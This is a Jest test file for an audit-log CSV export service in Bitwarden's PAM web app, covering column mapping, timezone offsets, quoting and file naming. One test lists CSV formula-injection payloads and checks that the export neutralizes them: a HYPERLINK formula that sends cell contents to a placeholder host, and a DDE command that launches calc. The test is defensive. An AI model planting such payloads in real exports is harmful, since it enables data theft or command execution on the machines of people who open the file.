import { TestBed } from "@angular/core/testing";
import * as papa from "papaparse";

import { DeviceType } from "@bitwarden/common/enums";
import { I18nService } from "@bitwarden/common/platform/abstractions/i18n.service";
import { I18nMockService } from "@bitwarden/components";

import { AuditRow } from "./access-audit-row";
import { AuditExportService } from "./audit-export.service";

function row(overrides: Partial<AuditRow> = {}): AuditRow {
  return {
    occurredAt: new Date("2026-06-30T12:00:00Z"),
    kindLabelKey: "pamAuditKindAccessActivated",
    actor: "Ada Lovelace",
    actorId: "user-ada",
    actorEmail: "ada@example.com",
    requester: "Grace Hopper",
    requesterId: "user-grace",
    requesterEmail: "grace@example.com",
    cipherName: "prod db",
    cipherId: "cipher-1",
    collectionName: "production",
    collectionId: "collection-1",
    ruleName: "Production access",
    ruleId: "rule-1",
    targetSystemName: null,
    accessConnectorName: null,
    detail: "Approved for the incident window.",
    ipAddress: "203.0.113.7",
    deviceType: DeviceType.ChromeBrowser,
    automated: false,
    inDoubt: false,
    requestId: "req-1",
    leaseId: "lease-1",
    duration: "4 hours",
    exactWindow: "Jun 30, 2026, 12:00 PM – Jun 30, 2026, 4:00 PM",
    extendedUntil: null,
    ...overrides,
  };
}

describe("AuditExportService", () => {
  let service: AuditExportService;

  beforeEach(() => {
    // UTC+5:30, so a timestamp written in UTC cannot pass.
    jest.spyOn(Date.prototype, "getTimezoneOffset").mockReturnValue(-330);
    TestBed.configureTestingModule({
      providers: [
        {
          provide: I18nService,
          useValue: new I18nMockService({
            pamAuditKindAccessActivated: "Access activated",
            pamAuditKindRuleCreated: "Access rule created",
            pamAuditKindAccessExtended: "Access extended",
            pamAuditKindAccessConnectorAssigned: "Access connector assigned to target",
            webApp: "Web app",
            server: "Server",
          }),
        },
      ],
    });
    service = TestBed.inject(AuditExportService);
  });

  afterEach(() => {
    jest.restoreAllMocks();
  });

  describe("toAuditExport", () => {
    it("maps a fully populated row onto the column contract", () => {
      expect(service.toAuditExport(row())).toEqual({
        timestamp: "2026-06-30T17:30:00.000+05:30",
        event: "Access activated",
        actorName: "Ada Lovelace",
        actorEmail: "ada@example.com",
        requesterName: "Grace Hopper",
        requesterEmail: "grace@example.com",
        itemName: "prod db",
        collectionName: "production",
        ruleName: "Production access",
        targetSystemName: "",
        accessConnectorName: "",
        grantedDuration: "4 hours",
        extendedUntil: "",
        detail: "Approved for the incident window.",
        automated: false,
        incomplete: false,
        ipAddress: "203.0.113.7",
        device: "Web app - Chrome",
        requestId: "req-1",
        leaseId: "lease-1",
      });
    });

    it.each([
      [-330, "2026-01-06T05:00:15.250+05:30"],
      [300, "2026-01-05T18:30:15.250-05:00"],
      [210, "2026-01-05T20:00:15.250-03:30"],
      [0, "2026-01-05T23:30:15.250+00:00"],
    ])(
      "writes the exporter's time with its UTC offset when getTimezoneOffset() is %i",
      (offset, expected) => {
        jest.spyOn(Date.prototype, "getTimezoneOffset").mockReturnValue(offset);

        const exported = service.toAuditExport(
          row({ occurredAt: new Date("2026-01-05T23:30:15.250Z") }),
        );

        expect(exported.timestamp).toBe(expected);
      },
    );

    it("takes the offset in force at the event, not at the export", () => {
      // Stockholm: UTC+1 in winter, UTC+2 in summer.
      jest.spyOn(Date.prototype, "getTimezoneOffset").mockImplementation(function (this: Date) {
        return this.getTime() < Date.parse("2026-03-29T01:00:00Z") ? -60 : -120;
      });

      const exported = service.toAuditExport(
        row({
          occurredAt: new Date("2026-01-05T23:30:15.250Z"),
          extendedUntil: "2026-07-01T18:30:00.000Z",
        }),
      );

      expect(exported.timestamp).toBe("2026-01-06T00:30:15.250+01:00");
      expect(exported.extendedUntil).toBe("2026-07-01T20:30:00.000+02:00");
    });

    it("renders every absent value as an empty cell", () => {
      const exported = service.toAuditExport(
        row({
          kindLabelKey: "pamAuditKindRuleCreated",
          actor: null,
          actorId: null,
          actorEmail: null,
          requester: null,
          requesterId: null,
          requesterEmail: null,
          cipherName: null,
          collectionName: null,
          ruleName: null,
          detail: null,
          ipAddress: null,
          deviceType: null,
          requestId: null,
          leaseId: null,
          duration: null,
          exactWindow: null,
          extendedUntil: null,
          automated: true,
          inDoubt: true,
        }),
      );

      expect(exported).toEqual({
        timestamp: "2026-06-30T17:30:00.000+05:30",
        event: "Access rule created",
        actorName: "",
        actorEmail: "",
        requesterName: "",
        requesterEmail: "",
        itemName: "",
        collectionName: "",
        ruleName: "",
        targetSystemName: "",
        accessConnectorName: "",
        grantedDuration: "",
        extendedUntil: "",
        detail: "",
        automated: true,
        incomplete: true,
        ipAddress: "",
        device: "",
        requestId: "",
        leaseId: "",
      });
      expect(JSON.stringify(exported)).not.toMatch(/null|undefined/);
    });

    it("carries the request's IP address and names its device as the drawer does", () => {
      const exported = service.toAuditExport(row());

      expect(exported.ipAddress).toBe("203.0.113.7");
      expect(exported.device).toBe("Web app - Chrome");
    });

    it("names a device with no platform by its category alone", () => {
      expect(service.toAuditExport(row({ deviceType: DeviceType.Server })).device).toBe("Server");
    });

    it("carries the target system and access connector a fleet event names", () => {
      const exported = service.toAuditExport(
        row({
          kindLabelKey: "pamAuditKindAccessConnectorAssigned",
          cipherName: null,
          collectionName: null,
          ruleName: null,
          targetSystemName: "prod-postgres-01",
          accessConnectorName: "eu-west-rotator",
        }),
      );

      expect(exported.targetSystemName).toBe("prod-postgres-01");
      expect(exported.accessConnectorName).toBe("eu-west-rotator");
    });

    it("leaves the item empty for a row whose item did not resolve", () => {
      const exported = service.toAuditExport(row({ cipherName: null, collectionName: null }));

      expect(exported.itemName).toBe("");
      expect(exported.collectionName).toBe("");
      expect(exported.ruleName).toBe("Production access");
    });

    it("localizes a duration that takes no substitution", () => {
      const exported = service.toAuditExport(row({ duration: "1 hour" }));

      expect(exported.grantedDuration).toBe("1 hour");
    });

    it("writes the new lease end for an extension, which carries no duration", () => {
      const exported = service.toAuditExport(
        row({
          kindLabelKey: "pamAuditKindAccessExtended",
          duration: null,
          exactWindow: null,
          extendedUntil: "2026-07-01T18:30:00.000Z",
        }),
      );

      expect(exported.grantedDuration).toBe("");
      expect(exported.extendedUntil).toBe("2026-07-02T00:00:00.000+05:30");
    });
  });

  describe("getAuditExport", () => {
    it("writes one record per row, in the order given", () => {
      const csv = service.getAuditExport([
        row({ detail: "first" }),
        row({ detail: "second" }),
        row({ detail: "third" }),
      ]);

      const parsed = papa.parse<Record<string, string>>(csv, { header: true });
      expect(parsed.data.map((record) => record.detail)).toEqual(["first", "second", "third"]);
    });

    it("quotes a detail containing a comma, a double quote and a newline", () => {
      const detail = 'Approved, but "read-only"\nper the incident notes';

      const parsed = papa.parse<Record<string, string>>(service.getAuditExport([row({ detail })]), {
        header: true,
      });

      expect(parsed.data).toHaveLength(1);
      expect(parsed.data[0].detail).toBe(detail);
      expect(parsed.data[0].event).toBe("Access activated");
    });

    // A leading trigger character would make the cell a formula the spreadsheet runs on open.
    it.each([
      ["=", '=HYPERLINK("http://example.test/"&A1,"click")'],
      ["+", "+1+1"],
      ["-", "-1+1"],
      ["@", '@SUM(1,1)*cmd|" /c calc"!A0'],
      ["a leading tab", "\t=1+1"],
      ["a leading carriage return", "\r=1+1"],
    ])("neutralizes a detail opening with %s", (_trigger, detail) => {
      const parsed = papa.parse<Record<string, string>>(service.getAuditExport([row({ detail })]), {
        header: true,
      });

      expect(parsed.data[0].detail).toBe(`'${detail}`);
    });

    it("keeps the original text behind the escape", () => {
      const detail = "=1+1";

      const parsed = papa.parse<Record<string, string>>(service.getAuditExport([row({ detail })]), {
        header: true,
      });

      expect(parsed.data[0].detail.slice(1)).toBe(detail);
    });

    it("neutralizes a name a member set on themselves", () => {
      const parsed = papa.parse<Record<string, string>>(
        service.getAuditExport([row({ actor: "=1+1", cipherName: "@SUM(1,1)" })]),
        { header: true },
      );

      expect(parsed.data[0].actorName).toBe("'=1+1");
      expect(parsed.data[0].itemName).toBe("'@SUM(1,1)");
    });

    it("writes an ordinary value through untouched", () => {
      const parsed = papa.parse<Record<string, string>>(service.getAuditExport([row()]), {
        header: true,
      });

      expect(parsed.data[0].detail).toBe("Approved for the incident window.");
      expect(parsed.data[0].actorName).toBe("Ada Lovelace");
      expect(parsed.data[0].timestamp).toBe("2026-06-30T17:30:00.000+05:30");
    });

    it("names the file with a PAM-specific prefix and a csv extension", () => {
      expect(service.getFileName()).toMatch(/^bitwarden_pam_audit_export_\d{14}\.csv$/);
    });
  });
});
